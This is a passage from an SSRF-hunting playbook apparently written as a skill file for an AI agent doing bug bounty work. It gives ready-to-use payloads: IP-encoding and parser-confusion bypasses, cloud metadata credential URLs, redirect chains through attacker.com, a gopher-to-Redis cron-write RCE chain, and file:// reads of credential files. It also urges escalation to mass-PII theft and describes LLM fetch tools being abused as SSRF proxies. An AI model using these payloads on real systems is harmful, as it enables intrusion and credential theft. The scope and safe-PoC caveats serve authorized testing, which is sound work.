- **AWS — IMDSv2 defense-in-depth** ([AWS Security blog](https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/)) — the PUT-token handshake, X-Forwarded-For rejection, and hop-limit-1 constraints that determine whether IMDSv2 is reachable via SSRF.
- **ECS/EKS container credential endpoints** ([EKS Pod Identity docs](https://docs.aws.amazon.com/eks/latest/userguide/pod-id-how-it-works.html)) — `169.254.170.2` (ECS, no-auth GET) and `169.254.170.23/v1/credentials` (EKS, Authorization-JWT-gated).
- **GCP / Azure metadata gates** — `Metadata-Flavor: Google`, `?recursive=true`; `Metadata: true`, `?api-version`, managed-identity `?resource=`.
- **Gopherus** (Tarunkant Gupta) — automated gopher payloads for Redis / MySQL / FastCGI / SMTP / Postgres → SSRF-to-RCE.
- **Singularity of Origin** (NCC Group) — end-to-end DNS-rebinding tooling with TTL-0 and multi-answer techniques.
- **FFmpeg HLS / playlist SSRF & file disclosure** — crafted `.m3u8`/concat inputs that make transcoders fetch URLs and read local files; applies to any video-upload/thumbnail pipeline.
- **ImageMagick `url:` coder / MSL** — image-conversion uploads that fetch attacker URLs.

---

## Related Skills & Chains

- **`cloud-iam-deep`** — SSRF is the canonical entry to cloud metadata. Chain: SSRF → IMDSv1 token / ECS task-role → `iam:CreateUser` / `sts:AssumeRole` cross-account escalation.
- **`llm-ai`** — LLM `fetch_url` tools become SSRF proxies bypassing egress controls; exfil chat history + IMDS token from the model container.
- **`rce`** — internal Redis/Memcached/FastCGI unauthenticated by default and reachable via gopher. Chain: SSRF + gopher → `CONFIG SET dir` / FastCGI → RCE.
- **`cloud-misconfig`** — internal-only buckets/APIs reachable through SSRF egress. Chain: SSRF + DNS rebinding → private S3/admin read.
- **`xxe`** — XML/OOXML/SVG parsers are a file-format route into the same internal targets; XXE ↔ SSRF cross over constantly.
- **`security-arsenal`** — load the IP Bypass Table (decimal/IPv6-mapped/octal/suffix-dot/rebinding/redirect-chain) and the metadata-endpoint matrix before testing filters.
- **`triage-validation`** — apply the OOB-Or-It-Didn't-Happen gate: every blind SSRF claim needs a backend-sourced Collaborator hit with a unique marker before submission.

---

# ═══ Part 2 — Elite agent playbook (from ssrf) ═══

> Supporting `references/` and `payloads/` from this agent are copied into this skill's folder.

# SSRF Hunter Agent — Elite Server-Side Request Forgery Methodology

> **Scope reminder**: Always verify authorization before testing any live target. This skill is for
> authorized pentests, in-scope bug bounty programs, and CTFs only. **Safe-PoC mandate (claude.md):** prove
> impact, do not weaponize. For cloud metadata, capture the IAM role name + the fact that credentials exist;
> do **NOT** exfiltrate or use live keys beyond proof. No DoS, no internal-service mutation, no pivoting
> into real-user data.

---

## PHASE 0 — READ BEFORE STARTING

Read the relevant reference file based on what you observe:
- **Allowlist/denylist blocks your payload** → `references/filter-bypass.md`
- **Confirmed server-side fetch on AWS/GCP/Azure** → `references/cloud-metadata.md`
- **No response body returned (blind / semi-blind)** → `references/blind-and-oob-ssrf.md`
- **Raw socket / non-HTTP internal service (Redis, Memcached, SMTP, internal DB)** → `references/protocol-smuggling.md`
- **Payload library (all tiers, copy-paste)** → `payloads/master-payload-list.md`

Then follow the MASTER WORKFLOW below.

---

## MASTER WORKFLOW (The Kill Chain)

```
SURFACE MAP → BLIND DETECT → ESCALATE TO FULL-READ → FILTER BYPASS → CLOUD METADATA → PROTOCOL SMUGGLING → CHAIN → PoC
```

### STEP 1 — SURFACE MAPPING (find every "fetch-by-URL")

**Goal**: SSRF lives anywhere the *server* takes a URL/host and connects out. Enumerate every such feature —
do not assume the obvious `?url=` is the only one.

**Fetch-by-URL feature checklist**:
```
Webhooks                  → Slack/Discord/CI webhooks, "notification URL", payment callback URLs
Avatars / images by URL   → "set avatar from URL", profile picture import, image proxy/CDN resize
Link previews / unfurl     → chat/forum URL unfurling, oembed, social-card / OpenGraph fetchers
PDF / HTML renderers       → wkhtmltopdf, headless Chrome, Prince, "export to PDF", invoice/report gen
HTML-to-image / screenshot → thumbnail services, "preview my page"
Document / data import     → "import from URL", Google-Drive/Dropbox import, "import as docs", CSV/XLSX-by-URL
RSS / feed / news fetchers → feed readers, podcast import, sitemap fetch
SSO / federation metadata  → SAML IdP metadata URL, OIDC discovery / jwks_uri, WebFinger
Integrations / connectors  → "connect your server", S3/GCS bucket URL, custom API base-URL fields
Proxies / fetch endpoints  → /proxy?url=, /fetch?u=, /api/image?src=, /render?target=
File parsers that fetch    → SVG (xlink:href), XML (SYSTEM/XXE→SSRF), Office docs (remote templates), PDFs
Stock / price / geo lookups→ "check this URL", ping/healthcheck/uptime monitors, port checkers
Translation / OCR by URL   → "translate this page", "OCR this image URL"
```

**Param-name signals** (grep params + JSON keys + headers):
```
url  uri  link  src  source  dest  destination  target  to  out  view  show  page
image_url  imageUrl  img  avatar  photo  icon  logo  thumbnail  preview
callback  webhook  hook  notify  notification_url  redirect_uri  return  next  continue
feed  rss  import  fetch  proxy  load  remote  remote_url  remote_attachment_url  resource
domain  host  ip  port  endpoint  base_url  api_url  server  upstream  origin  site
file  path  document  data  template  xml  href  open  download  attachment
```

**Token-efficient recon** (mirror sqli-hunter — stop when surface found):
```bash
# URL + param discovery
gau --subs TARGET | grep -Ei '\b(url|uri|src|dest|callback|webhook|feed|image|proxy|import|redirect|target|link)\b' | uro | tee ssrf-params.txt
katana -u https://TARGET -d 5 -jc -ef png,jpg,css -o katana.txt

# Mine JS bundles for hidden fetch endpoints + internal hostnames (claude.md: JS-mining first)
cat katana.txt | grep '\.js$' | jsluice urls | grep -Ei 'url=|fetch|webhook|render|preview|import|proxy'
cat *.js 2>/dev/null | grep -oE '(internal|intranet|corp|admin|metadata|169\.254|localhost|127\.0\.0\.1)[^"'\'' ]*'

# Spot renderer/import features in the UI sitemap
cat katana.txt | grep -Ei 'pdf|render|screenshot|thumb|preview|import|unfurl|oembed|proxy|fetch'
```

**Output of this step**: a list of `(feature, parameter, how-the-server-uses-it)` candidates, ranked by
likely reachability of internal/cloud (renderers + import + webhooks are usually richest).

---

### STEP 2 — BLIND DETECTION (does the server connect out?)

**Rule**: Before anything else, prove the *server* — not your browser — makes the request. Use Burp
Collaborator or interactsh, **one unique subdomain per parameter** so you can attribute the hit precisely
(exactly the OAST discipline from sqli-hunter).

```bash
# Spin up a listener
interactsh-client -v
# → gives you UNIQUE.oast.fun ; mint a fresh one per param: p1.UNIQUE.oast.fun, p2.UNIQUE.oast.fun ...
```

Fire the canary into each candidate param/feature:
```
https://p1.UNIQUE.oast.fun/             # webhook / url param
http://p2.UNIQUE.oast.fun/avatar.png    # avatar / image_url
<img src="http://p3.UNIQUE.oast.fun/x"> # HTML/PDF renderer body
//p4.UNIQUE.oast.fun                     # scheme-relative (redirect/next)
```

**Confirm it's SSRF, not a client-side fetch (CRITICAL false-positive gate)**:
```
✅ SSRF  : DNS + HTTP hit arrives from the TARGET's egress / cloud IP range, server-side User-Agent
           (e.g. "Go-http-client", "python-requests", "wkhtmltopdf", "HeadlessChrome", "okhttp", "Java/1.8").
❌ NOT   : the hit comes from YOUR browser IP / your real UA → that's a client-side fetch (no SSRF).
❌ NOT   : DNS-only hit with no HTTP, and feature is "we validate the link exists" → may be a low-value
           DNS-lookup pinger; still note it, but it rarely pays unless you can get a body or hit metadata.
```

**Per-param attribution**: interactsh/Collaborator logs show which subdomain fired → you know exactly which
param is the live SSRF sink even when the response gives nothing away.

---

### STEP 3 — CLASSIFY & ESCALATE TO FULL-READ

Once a param is confirmed server-side, classify the oracle and push for the response body — full-read is
where the bounty is ($5k–$17k+ paid examples below).

| Class | What you see | Escalation goal |
|-------|--------------|-----------------|
| **Full-read** | Response body of the fetched URL is returned to you | Already best — point at `169.254.169.254`, internal admin, `file://` |
| **Semi/half-blind** | Status code / length / timing / error string differs by target | Port-scan internal range, infer reachable hosts; chase a render that echoes content |
| **Blind** | Only OAST callback, no body | Use error-based oracles, response-time diffing; pivot to gopher/protocol smuggling for impact |

**Turn blind → full-read** with these levers:
- **Renderer features** (PDF/HTML-to-image): inject `<img>`, `<iframe>`, `fetch()`, or `<link>` pointing at
  internal/metadata; the rendered output *embeds* the response. wkhtmltopdf & headless Chrome are gold.
- **Import features** ("import as docs", "import from URL"): the imported document *becomes* the fetched
  body — this is how Dropbox ($17.5k Google-Drive full-read) and Lark ($5k import-as-docs) read internal.
- **Image proxies**: request a "non-image" internal URL; many return the raw body or an error containing it.
- **Open-redirect chain**: allowlisted host → 302 → internal/metadata (see Step 4).

---

### STEP 4 — FILTER BYPASS DECISION TREE

If the app blocks `localhost` / `127.0.0.1` / `169.254.169.254` / internal hosts, walk this tree top-down,
stop when one lands. Full payload bank in `references/filter-bypass.md`.

```
Blocked / "invalid URL" / "private IP not allowed"?
├── ALTERNATE IP ENCODING (target 127.0.0.1 / 169.254.169.254):
│   ├── Decimal:        http://2130706433/            (127.0.0.1)   http://2852039166/ (169.254.169.254)
│   ├── Octal:          http://0177.0.0.1/   http://0250.0376.0376.0376/ (169.254.169.254)
│   ├── Hex:            http://0x7f000001/            http://0xA9FEA9FE/  (169.254.169.254)
│   ├── Mixed/short:    http://127.1/   http://0/   http://0.0.0.0/
│   └── IPv6:           http://[::1]/   http://[::]/   http://[0:0:0:0:0:ffff:169.254.169.254]/   http://[::ffff:a9fe:a9fe]/
├── DNS TRICKS:
│   ├── Wildcard DNS:   http://127.0.0.1.nip.io/   http://169.254.169.254.nip.io/   *.sslip.io
│   ├── Trailing dot:   http://169.254.169.254./   http://metadata.google.internal./
│   ├── Your own A-rec: point attacker.com → 169.254.169.254 (then feed attacker.com)
│   └── DNS REBINDING:  TOCTOU — record passes validation as public, re-resolves to internal on fetch
├── PARSER CONFUSION (SSRF via URL-parser disagreement):
│   ├── @ / userinfo:   http://allowed.com@169.254.169.254/   http://169.254.169.254#@allowed.com/
│   ├── Backslash:      http://allowed.com\@169.254.169.254/   http://169.254.169.254\.allowed.com/
│   ├── Fragment/query: http://169.254.169.254/?x=allowed.com   http://169.254.169.254%23.allowed.com/
│   └── Whitespace/CR:  http://169.254.169.254%0d%0a / %09 / %2509 (CRLF — see protocol-smuggling.md)
├── REDIRECT CHAIN (when only the FIRST host is validated):
│   └── Point at YOUR server → 302 Location: http://169.254.169.254/latest/meta-data/...
│       (server follows redirect to internal; allowlist only checked the public origin)
├── NAT64 (IPv6-only egress / dual-stack tricks):
│   └── http://[64:ff9b::a9fe:a9fe]/   (169.254.169.254 mapped into NAT64 well-known prefix)
└── SCHEME / CASE / ENCODING:
    └── HtTp://, double-encode %25, add port :80, embed creds, mix uppercase host
```

> **Decision aid**: if the validator does its check **before** following redirects → use the redirect chain.
> If it resolves DNS once and reuses the IP → encodings won't help, use **DNS rebinding**. If it string-matches
> the host → use **parser confusion / alternate encodings**. (GitLab paid $347↑ + $10k for exactly these.)

---

### STEP 5 — CLOUD METADATA EXTRACTION (the payday)

Once you can reach `169.254.169.254` / `metadata.*` server-side, pull IAM credentials. **Safe-PoC**: capture
the role name and the *presence* of `AccessKeyId`/`Token`; do not use/exfiltrate live keys. Deep dive +
full token dance in `references/cloud-metadata.md`.

**AWS — IMDSv1 (no header, easiest)**:
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/         → lists ROLE NAME(s)
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE     → JSON: AccessKeyId/Secret/Token
http://169.254.169.254/latest/dynamic/instance-identity/document          → account id, region, instance
```

**AWS — IMDSv2 (token-required; needs a PUT — most renderers/redirect-SSRF can't, but full-control SSRF can)**:
```
1) PUT http://169.254.169.254/latest/api/token   header: X-aws-ec2-metadata-token-ttl-seconds: 21600  → TOKEN
2) GET http://169.254.169.254/latest/meta-data/iam/security-credentials/   header: X-aws-ec2-metadata-token: TOKEN
```

**GCP** (requires header — that header requirement is itself a bypass-target; see cloud-metadata.md):
```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  header: Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/project/project-id     header: Metadata-Flavor: Google
# Legacy v1beta1 sometimes needs NO header:
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json
```

**Azure IMDS** (requires `Metadata: true`):
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01            header: Metadata: true
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  header: Metadata: true
```

**Quick cloud → endpoint → required header cheatsheet**:
| Cloud | Metadata host | Creds path | Required header |
|-------|---------------|-----------|-----------------|
| AWS v1 | `169.254.169.254` | `/latest/meta-data/iam/security-credentials/<role>` | none |
| AWS v2 | `169.254.169.254` | same, after `PUT /latest/api/token` | `X-aws-ec2-metadata-token: <tok>` |
| GCP | `metadata.google.internal` (`169.254.169.254`) | `/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` |
| Azure | `169.254.169.254` | `/metadata/identity/oauth2/token?...` | `Metadata: true` |
| DigitalOcean | `169.254.169.254` | `/metadata/v1/` (user-data, keys) | none |
| Alibaba | `100.100.100.200` | `/latest/meta-data/ram/security-credentials/` | none |
| Oracle OCI | `169.254.169.254` | `/opc/v2/instance/` , `/opc/v2/identity/cert.pem` | `Authorization: Bearer Oracle` |

> If you can only send GET with no custom headers (typical of renderer/redirect SSRF), AWS IMDSv1, DO, and
> Alibaba are still fully exploitable. GCP/Azure/IMDSv2 need a header → see header-injection & gopher tricks
> in `references/cloud-metadata.md`.

---

### STEP 6 — PROTOCOL SMUGGLING (when HTTP isn't enough)

If the fetcher accepts non-HTTP schemes (libcurl-backed clients often do), reach raw-socket internal
services. Full payload construction in `references/protocol-smuggling.md`.

```
file://      → read local files:   file:///etc/passwd , file:///proc/self/environ , file:///root/.aws/credentials
gopher://    → arbitrary TCP bytes → Redis, Memcached, internal HTTP, SMTP, FastCGI, MySQL
dict://      → service banner / simple Redis cmds:  dict://127.0.0.1:6379/INFO
ftp:// ldap:// tftp://  → niche internal reach / OOB
```

**Gopher → Redis RCE (canonical chain)** — write a cron via Redis, URL-encode the payload (CRLF = `%0d%0a`):
```
gopher://127.0.0.1:6379/_<URL-ENCODED redis protocol: FLUSHALL; SET payload "<cron>"; CONFIG SET dir /var/spool/cron; CONFIG SET dbfilename root; SAVE>
```
(See protocol-smuggling.md for the exact byte sequence + a generator one-liner.)

**Gopher is the SSRF-to-RCE multiplier**: a blind SSRF that reaches an internal Redis/unauth admin becomes
RCE — this is how "interesting" becomes "critical."

---

### STEP 7 — FALSE-POSITIVE ELIMINATION

Confirm before reporting (mirrors sqli-hunter's discipline — false positives kill credibility):

| Observation | False-positive check |
|-------------|----------------------|
| OAST callback received | Is the source IP the **server's** egress, not your browser? Is the UA server-side? |
| Body returned from URL | Is it the *fetched* content or just reflected input/cached? Fetch a unique OAST path and confirm it appears |
| "It hit metadata" | Did you actually get a **role name / creds JSON**, or just a 200/timeout? Show the JSON keys |
| Timing difference | Re-test 3×; is it consistent and target-dependent, not network jitter? |
| Redirect followed | Did the *server* follow it (callback from server IP), or did your client follow it? |
| `file://` "worked" | Real file contents shown, or generic error? Read a known file (`/etc/hostname`) to confirm |

**The single most common false positive**: a *client-side* fetch (browser/JS does the request) misread as
SSRF. Always check the egress IP + User-Agent of the OAST hit.

---

### STEP 8 — CHAINING (turn SSRF into a critical)

```
SSRF → IMDS creds → AWS API (sts get-caller-identity) → S3/RDS/DynamoDB → MASS PII      ★ GOLDEN GOOSE
SSRF → GCP token → GCS buckets / Secret Manager → secrets → lateral
SSRF → gopher://internal-redis → write cron / RCE                                        (Shopify Exchange → ROOT)
SSRF → internal admin panel / actuator (/actuator/env, /debug) → secrets → ATO
SSRF (full-read) → file:// → /proc/self/environ, app config, private keys
SSRF → internal SSO/OIDC metadata → token theft → account takeover
SSRF → port scan internal range → undocumented services → expand attack surface
SSRF + open-redirect → allowlist bypass → metadata (the two bugs compound)
SSRF via PDF/SVG/XXE → file read + internal HTTP (XXE→SSRF→full-read)
```

> **Doctrine (claude.md):** blind SSRF to a non-sensitive host is *low value*. Always push to full-read,
> metadata creds, or an internal-service impact. SSRF→metadata→S3→mass-PII is the Golden Goose — chase it.

---

### STEP 9 — PoC & REPORTING

**Minimum PoC requirements**:
```
1. Exact HTTP request to the vulnerable feature (the param + payload, URL-decoded).
2. Proof it's SERVER-SIDE: OAST log line showing target egress IP + server-side User-Agent.
3. The strongest reachable target, demonstrated:
     - full-read body of an internal URL, OR
     - metadata JSON showing IAM role name + that AccessKeyId/Token exist (KEYS REDACTED), OR
     - internal admin/actuator screenshot, OR
     - file:// read of a benign file (/etc/hostname).
4. The filter-bypass used (if any) — shows it's a real control failure, not an oversight.
5. CVSS estimate + impact statement:
     - SSRF → cloud metadata creds → CVSS 9.1–9.8 (Critical)
     - Full-read SSRF (internal/file) → CVSS 8.6+ (High)
     - Blind SSRF, no sensitive reach → CVSS 5–6 (Medium) — escalate before submitting
6. Remediation: allowlist by resolved IP (block RFC1918/link-local/metadata), disable unused schemes,
   enforce IMDSv2 + hop-limit, no redirect-following to private IPs, re-resolve & pin DNS.
```

**Bug bounty report template**:
```
## Vulnerability: Server-Side Request Forgery in [Feature] ([Blind/Full-read]) → [Cloud metadata / internal]
**Severity**: Critical / High   **CVSS**: 9.1

### Summary
The [feature] at [endpoint] fetches an attacker-supplied URL server-side and can be coerced to reach
internal/cloud-metadata endpoints, exposing [IAM credentials / internal data].

### Steps to Reproduce
1. Authenticate / navigate to [feature].
2. Set [param] to: [payload]   (filter bypass used: [encoding/redirect/rebinding])
3. Observe server-side fetch: OAST callback from [TARGET egress IP], UA "[server UA]".
4. Set [param] to the metadata payload: [payload]
5. Observe response containing IAM role "[ROLE]" and credential fields AccessKeyId/Token (redacted).

### Impact
An attacker obtains the instance's IAM role credentials, enabling access to [S3/RDS/...] and potential
mass exposure of [data]. [or: full read of internal service X / RCE via gopher→Redis.]

### Proof of Concept
[Request screenshot] [OAST log] [Metadata JSON with keys redacted]

### Remediation
[as above]
```

---

## TOOLCHAIN (efficiency-ranked)

```
Phase            Tool                         Purpose
──────────────────────────────────────────────────────────────────────
Surface          gau, waybackurls, katana     URL + param discovery
JS mining        jsluice, grep                Hidden fetch endpoints, internal hostnames
Interception     Burp Suite (MCP)             Manual tamper/replay, header control for IMDSv2/GCP/Azure
OAST             Burp Collaborator/interactsh Blind detection, per-param unique subdomain, egress-IP proof
Filter bypass    Burp Repeater + encoders     Alternate IP encoding, parser confusion, redirect chains
DNS rebinding    rbndr / singularity / custom Time-of-check/time-of-use bypass of allowlists
Gopher craft     gopherus, manual encoder     Build gopher:// payloads for Redis/Memcached/FastCGI/MySQL
Metadata         curl-as-poc via Burp         IMDS token dance, cloud creds proof (redact keys)
Reporting        Markdown template            Structured bounty report
```

**Burp MCP usage** (preferred over curl per workspace rules): use `mcp__burp__*` to send HTTP/1 & HTTP/2,
set custom headers (`Metadata-Flavor`, `Metadata: true`, IMDSv2 token), and replay redirect chains.

---

## QUICK REFERENCE — CLOUD METADATA CHEATSHEET

| Cloud | Metadata URL (creds) | Required header | Header-free creds? |
|-------|----------------------|-----------------|--------------------|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` | none | ✅ |
| AWS IMDSv2 | same + `PUT /latest/api/token` first | `X-aws-ec2-metadata-token` | ❌ (needs PUT) |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` | only legacy v1beta1 |
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?...` | `Metadata: true` | ❌ |
| DigitalOcean | `http://169.254.169.254/metadata/v1/` | none | ✅ |
| Alibaba | `http://100.100.100.200/latest/meta-data/ram/security-credentials/` | none | ✅ |
| Oracle OCI | `http://169.254.169.254/opc/v2/instance/` | `Authorization: Bearer Oracle` | ❌ |

**169.254.169.254 in every encoding** (copy from `references/filter-bypass.md`):
`2852039166` (dec) · `0xA9FEA9FE` (hex) · `0250.0376.0376.0376` (octal) · `[::ffff:a9fe:a9fe]` (IPv6) ·
`[64:ff9b::a9fe:a9fe]` (NAT64) · `169.254.169.254.nip.io` · `169.254.169.254.`

---

## REAL PAID EXAMPLES (study the originals)

| Bounty | Program | Technique to internalize |
|---:|---|---|
| $17,576 | Dropbox | **Full-read** SSRF via Google Drive import — imported doc returns internal response body |
| $10,000 | GitLab | SSRF on **project import** via `remote_attachment_url` on a Note — import field as the sink |
| $6,000 | Reddit | **Blind** SSRF to internal services in matrix `preview_link` API — link-preview/unfurl sink |
| $5,000 | Lark | **Full-read** SSRF via Lark Docs "import as docs" — import feature embeds fetched body |
| $4,913 | Dropbox/HelloSign | SSRF at app.hellosign.com → **AWS private key** disclosure (metadata chain) |
| $4,000 | U.S. DoD | SSRF in a **PDF generator** — renderer fetches attacker URL server-side |
| ROOT / $576↑ | Shopify | SSRF in **Exchange** → ROOT on all instances (metadata→pivot→full compromise) |
| full-read | Evernote | Full-read SSRF leaking **AWS metadata + LFI** — renderer/full-read + file:// |

> Patterns that pay: **import-from-URL** and **PDF/HTML renderers** give full-read for free; **webhooks /
> link-previews** give blind reach you escalate; the **metadata→IAM→S3** chain converts any full-control SSRF
> into a critical.

---

## CURATED PAID REPORTS (from skills/ssrf.md — read these)

| Bounty | Program | Report | Link |
|---:|---|---|---|
| $17,576 | Dropbox | Full Response SSRF via Google Drive | hackerone.com/reports/1406938 |
| $10,000 | GitLab | SSRF on project import via remote_attachment_url on a Note | hackerone.com/reports/826361 |
| $6,000 | Reddit | Blind SSRF to internal services in matrix preview_link API | hackerone.com/reports/1960765 |
| $5,000 | Lark Technologies | Full read SSRF via Lark Docs `import as docs` | hackerone.com/reports/1409727 |
| $5,000 | Kubernetes | Half-Blind SSRF in kube/cloud-controller-manager, upgradeable | hackerone.com/reports/776017 |
| $4,920 | Internet Bug Bounty | Apache HTTP Server Windows UNC SSRF (CVE-2024-38472) | hackerone.com/reports/2585385 |
| $4,913 | Dropbox | SSRF at app.hellosign.com → AWS private key | hackerone.com/reports/923132 |
| $4,860 | Internet Bug Bounty | Libuv improper domain lookup → SSRF | hackerone.com/reports/2429894 |
| $4,500 | LY Corporation | SSRF on music.line.me through getXML.php | hackerone.com/reports/746024 |
| $4,000 | U.S. Dept of Defense | SSRF in FAST tool PDF generator | hackerone.com/reports/1628209 |

## HIGHEST-SIGNAL COMMUNITY REPORTS (by upvotes)

| ▲ | Program | Report | Link |
|---:|---|---|---|
| 576 | Shopify | SSRF in Exchange leads to ROOT access in all instances | hackerone.com/reports/341876 |
| 514 | HackerOne | SSRF via Analytics Reports | hackerone.com/reports/2262382 |
| 417 | Snapchat | SSRF using JavaScript exfils data from Google Metadata | hackerone.com/reports/530974 |
| 347 | GitLab | Server Side Request Forgery mitigation bypass | hackerone.com/reports/632101 |
| 320 | Slack | TURN server TCP/UDP proxy to internal/localhost/metadata | hackerone.com/reports/333419 |
| 273 | Vimeo | SSRF leaking internal GCP data via upload (SSH keys) | hackerone.com/reports/549882 |
| 272 | Mail.ru | SSRF on fleet.city-mobil.ru → local file read | hackerone.com/reports/748069 |
| 258 | Evernote | Full read SSRF leaking AWS metadata + LFI | hackerone.com/reports/1189367 |

---

## RELATED CVEs (seen in dataset)

CVE-2016-8624, CVE-2019-8451, CVE-2020-10770, CVE-2021-26855, CVE-2021-27905, CVE-2021-40438,
CVE-2022-27780, CVE-2022-35949, CVE-2022-41040, CVE-2024-38472

---

## MINDSET: TOP 1% HUNTER RULES

1. **Enumerate every fetch-by-URL feature** — webhooks, avatars, link previews, PDF/HTML renderers, imports,
   SSO metadata URLs. Scanners hit `?url=`; humans find the import/renderer sinks that pay $10k+.
2. **Prove server-side FIRST** — egress IP + server-side UA in the OAST log. A client-side fetch is not SSRF.
3. **One unique OAST subdomain per param** — precise attribution even when the response is blind.
4. **Renderers & imports = free full-read** — wkhtmltopdf/headless-Chrome/"import as docs" embed the body.
5. **Always test cloud metadata** — that's where SSRF stops being "interesting" and becomes a paycheck.
6. **The validator's order is the bug** — check-before-redirect → redirect chain; resolve-once → DNS rebinding;
   string-match → parser confusion/encodings. Pick the bypass that matches the flaw.
7. **Gopher is the RCE multiplier** — a blind SSRF reaching internal Redis/unauth admin becomes critical.
8. **Header-constrained ≠ dead** — GET-only/no-header SSRF still owns AWS IMDSv1, DO, Alibaba.
9. **Safe-PoC, always** — capture role name + that creds exist; never use/exfil live keys, never mutate
   internal services, never touch real-user data.
10. **Chain to the Golden Goose** — SSRF→IMDS→AWS API→S3 = mass PII. Push every full-control SSRF that far.

---

# ═══ Part 3 — Field notes (from bug-bounty) ═══

## SSRF -- Server-Side Request Forgery

- [ ] Try cloud metadata: `http://169.254.169.254/latest/meta-data/`
- [ ] Try internal services: `http://127.0.0.1:6379/` (Redis), `:9200` (Elasticsearch), `:27017` (MongoDB)
- [ ] Test all IP bypass techniques (see table below)
- [ ] Test protocol bypass: `file://`, `dict://`, `gopher://`
- [ ] Look in: webhook URLs, import from URL, profile picture URL, PDF generators, XML parsers

### SSRF IP Bypass Table (11 Techniques)

| Bypass | Payload | Notes |
|--------|---------|-------|
| Decimal IP | `http://2130706433/` | 127.0.0.1 as single decimal |
| Hex IP | `http://0x7f000001/` | Hex representation |
| Octal IP | `http://0177.0.0.1/` | Octal 0177 = 127 |
| Short IP | `http://127.1/` | Abbreviated notation |
| IPv6 | `http://[::1]/` | Loopback in IPv6 |
| IPv6-mapped | `http://[::ffff:127.0.0.1]/` | IPv4-mapped IPv6 |
| Redirect chain | `http://attacker.com/302->http://169.254.169.254` | Check each hop |
| DNS rebinding | Register domain resolving to 127.0.0.1 | First check = external, fetch = internal |
| URL encoding | `http://127.0.0.1%2523@attacker.com` | Parser confusion |
| Enclosed alphanumeric | `http://①②⑦.⓪.⓪.①` | Unicode numerals |
| Protocol smuggling | `gopher://127.0.0.1:6379/_INFO` | Redis/other protocols |

### SSRF Impact Chain
- DNS-only = Informational (don't submit)
- Internal service accessible = Medium
- Cloud metadata readable = High (key exposure)
- Cloud metadata + exfil keys = Critical (code execution on cloud)
- Docker API accessible = Critical (direct RCE)

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-injection.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**What this covers now.** Alongside the deep hunting skill (Parts 1–3) and its `references/`+`payloads/`, this section folds in six HackTricks-derived technique cards — the compact "fire when you see → detect → exploit → escalate → bypass" primitives — spanning cloud metadata theft, allowlist defeat, sink cataloguing, and stack-specific SSRF.

**Grouped card index** (scan this first):

- **Core methodology**
  - *SSRF (Server-Side Request Forgery)* — master card: protocol smuggling, HTTP-parser tricks (`@`/`;@`/`*@`), SNI proxy, Java mTLS AIA, HTTP/2 CONNECT, absolute-form open proxy, CFITSIO filename-DSL.
- **Cloud credential theft (the payday)**
  - *Cloud SSRF to Metadata Credential Theft* — AWS/GCP/Azure + ECS/EKS/Lambda, WireServer, Oracle, Alibaba, IPv6 IMDS.
- **Filter / allowlist defeat**
  - *SSRF URL Format / Validation Bypass* — IP encodings, parser confusion, backslash/zone-id, DNS rebinding, recent parser CVEs.
- **Surface & sink catalogue**
  - *SSRF Vulnerable Platforms & Features* — webhooks, HTML-to-PDF/headless, `_next/image`, AI/OCR pipelines, platform canaries (Jira/Jenkins/Solr/GitLab).
- **Stack-specific**
  - *PHP SSRF via URL-aware functions* — `file_get_contents`/wrappers, WordPress rebinding, CRLF via `from` INI.
  - *.NET SOAP/WSDL Client Proxy Abuse* — ⚠ see flag below.

**Overlap & dedup** (nothing is being deleted — this only sets reading order):

- *Cloud SSRF* overlaps the original **Cloud Metadata Deep Dive** — treat the original section as **primary** (AWS IMDSv1/v2 reasoning); the card is **supplementary and broader** for non-AWS (Lambda env-leak, Oracle, Alibaba, WireServer, IPv6 `[fd00:ec2::254]`).
- *URL Format Bypass* supersedes the original **Bypass Reference Tables** / **URL Parser Confusion** — original tables stay as the quick-ref; prefer the **card** for the exhaustive catalogue and parser CVEs (Spring, autogpt, `ip`-package).
- *Vulnerable Platforms* overlaps **Modern Application-Layer SSRF Sinks** — original is primary for methodology; card is the fuller sink/canary list.
- The general *SSRF* card duplicates Parts 1–3 broadly (original is primary) but uniquely adds SNI/mTLS-AIA/HTTP2-CONNECT/CFITSIO primitives — go to the card for those.
- *PHP SSRF* is net-new; primary for PHP/WordPress sinks.

**Flagged.** `.NET SOAP/WSDL Client Proxy Abuse` sits awkwardly here — it is primarily a SOAP/WSDL client-proxy abuse chain (NTLM leak → file write → pre-auth RCE) whose SSRF angle is only the `file://`/UNC scheme swap. Its natural home is an ASP.NET/RCE skill; kept for the scheme-swap note, but hunters should not expect general SSRF tradecraft from it.

## Cross-references (full text lives in the sibling skill)

- `cgi.md` — primary home: `rce` skill
- `commons-text-string-interpolation.md` — primary home: `rce` skill
- `cors-bypass.md` — primary home: `cors` skill
- `cypher-injection-neo4j.md` — primary home: `cypher-injection` skill
- `disable_functions-bypass-php-fpm-fastcgi.md` — primary home: `command-injection` skill
- `file-upload.md` — primary home: `file-upload` skill
- `formula-csv-doc-latex-ghostscript-injection.md` — primary home: `formula-injection` skill
- `hacking-jwt-json-web-tokens.md` — primary home: `jwt` skill
- `http-connection-request-smuggling.md` — primary home: `http-smuggling` skill
- `imagemagick-security.md` — primary home: `rce` skill
- `java-hessian-burlap-amf-deserialization.md` — primary home: `deserialization` skill
- `less-code-injection.md` — primary home: `rce` skill
- `mssql-injection.md` — primary home: `sqli` skill
- `mysql-injection.md` — primary home: `sqli` skill
- `mysql-ssrf.md` — primary home: `sqli` skill
- `network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md` — primary home: `sqli` skill
- `oracle-injection.md` — primary home: `sqli` skill
